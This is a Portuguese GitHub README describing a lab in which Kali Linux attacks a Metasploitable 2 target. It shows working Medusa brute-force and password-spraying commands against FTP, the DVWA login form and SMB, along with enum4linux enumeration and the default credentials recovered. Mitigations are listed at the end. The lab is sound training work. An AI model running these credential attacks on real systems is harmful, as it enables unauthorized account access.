# Laboratório de Ataques de Força Bruta: Kali Linux & Metasploitable 2

![Ambiente](https://shields.io)
![Atacante](https://shields.io)
![Alvo](https://shields.io)

> **Aviso Legal:** Este projeto foi desenvolvido estritamente para fins educacionais em um ambiente de laboratório isolado e controlado. Nunca execute técnicas de intrusão em sistemas sem autorização explícita.

## 📋 Objetivo do Projeto

Demonstrar na prática o funcionamento de ataques de **Força Bruta (Brute Force)** e **Password Spraying** contra serviços expostos (FTP, HTTP e SMB), explorando falhas de autenticação e políticas de senhas fracas em um ambiente controlado.

---

## 🖥️ Topologia do Laboratório

| Função | Sistema Operacional | Endereço IP |
| :--- | :--- | :--- |
| **Atacante** | Kali Linux | `192.168.56.101` |
| **Alvo** | Metasploitable 2 | `192.168.56.102` |

---

## 📚 Conceitos Fundamentais

* **Brute Force (Força Bruta):** Técnica automatizada que testa diversas combinações possíveis de usuários e senhas até encontrar a credencial válida.
* **Password Spraying:** Variação discreta da força bruta em que poucas senhas comuns são testadas contra uma lista ampla de usuários simultaneamente, evitando bloqueios de conta (*account lockout*).
* **Credential Stuffing:** Uso automatizado de pares de e-mail/usuário e senha vazados em outros serviços para tentar acesso em diferentes plataformas.

---

## 🛠️ Ferramentas Analisadas no Kali Linux

| Ferramenta | Categoria | Características Principais |
| :--- | :--- | :--- |
| **Medusa** | Online (Rede) | Rápida e paralela; suporta múltiplos protocolos (HTTP, FTP, SSH, SMB, RDP, Telnet, POP, SMTP). |
| **Hydra** | Online (Rede) | Suporte a mais de 50 protocolos de rede. Não indicada para quebra offline de hashes. |
| **Ncrack** | Online (Rede) | Focada em redes maiores e ambientes distribuídos; possui recursos para reduzir detecção, mas é menos flexível para aplicações web. |
| **Patator** | Online (Rede) | Modular e altamente customizável para ajustes finos contra defesas específicas (indicada para usuários experientes). |
| **WPScan** | Web (CMS) | Especializada em auditoria de segurança e enumeração/força bruta em sites WordPress. |
| **John the Ripper** | Offline | Focada na quebra de hashes já extraídos, ideal para auditorias internas. |

---

## 🚀 Execução Prática (Step-by-Step)

### 1. Força Bruta em Serviço FTP

Ataque automatizado contra o serviço FTP utilizando wordlists de usuários e senhas com 6 threads simultâneas:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

* **Resultado obtido:** `ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]`

---

### 2. Força Bruta em Aplicação Web (HTTP - DVWA)

Ataque direcionado ao formulário de login da aplicação **DVWA** (*Damn Vulnerable Web Application*), identificando a falha pela mensagem de retorno `Login failed`:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

* **Resultado obtido:** `ACCOUNT FOUND: [http] Host: 192.168.56.102 User: msfadmin Password: password [SUCCESS]`

---

### 3. Enumeração e Password Spraying em Serviço SMB

#### Passo 3.1: Enumeração de Usuários
Coleta de informações do serviço SMB para identificar contas válidas no sistema alvo e salvar a saída para análise:

```bash
# Executa a enumeração completa e salva no arquivo de texto
enum4linux -a 192.168.56.102 | tee enum4_output.txt

# Analisa o arquivo gerado para identificar os usuários
less enum4_output.txt
```

#### Passo 3.2: Criação das Wordlists
Montagem da lista de usuários identificados e de uma lista curta de senhas comuns para o ataque discreto:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "123456\npassword\nWelcome123\nmsfadmin" > senhas_spray.txt
```

#### Passo 3.3: Execução do Password Spraying
Execução do Medusa contra o módulo `smbnt` controlando o paralelismo para manter discrição:

```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

* **Resultado obtido:** `ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`

#### Passo 3.4: Validação de Acesso
Confirmação da autenticidade da credencial descoberta listando os compartilhamentos disponíveis via `smbclient`:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

* **Resultado obtido:** Acesso realizado com sucesso utilizando as credenciais obtidas, listando os compartilhamentos SMB do servidor alvo.

---

## 📸 Evidências

### Ambiente de Laboratório
![Ambiente de Laboratório](./imagens/medusa-laboratorio.png)

### Execução dos Comandos
![Execução dos Comandos](./imagens/medusa-comandos.png)

### Credencial Encontrada
![Credencial Encontrada](./imagens/medusa-encontraCredencial.png)

### Validação de Login
![Validação de Login](./imagens/medusa-login.png)

---

## 🛡️ Medidas de Mitigação

Para proteger ambientes reais contra os ataques demonstrados neste laboratório, recomenda-se:

* **Política de Senhas Fortes:** Exigir senhas complexas, longas e únicas, bloqueando termos previsíveis e senhas padrão.
* **Bloqueio e Limitação de Tentativas (Rate Limiting):** Implementar ferramentas como *Fail2Ban* ou políticas de *Account Lockout* para bloquear IPs ou contas após tentativas falhas consecutivas.
* **Autenticação Multifator (MFA):** Adicionar uma segunda camada de verificação para impedir o acesso mesmo em caso de comprometimento da senha.
* **Desativação de Serviços Legados:** Substituir protocolos inseguros (como FTP e SMBv1) por alternativas criptografadas (SFTP, SSH com chaves, SMBv3).

---

## 👤 Autor

Desenvolvido por **Caio Barbosa do Vale Paiva** — [GitHub](https://github.com/kiopaiva77)

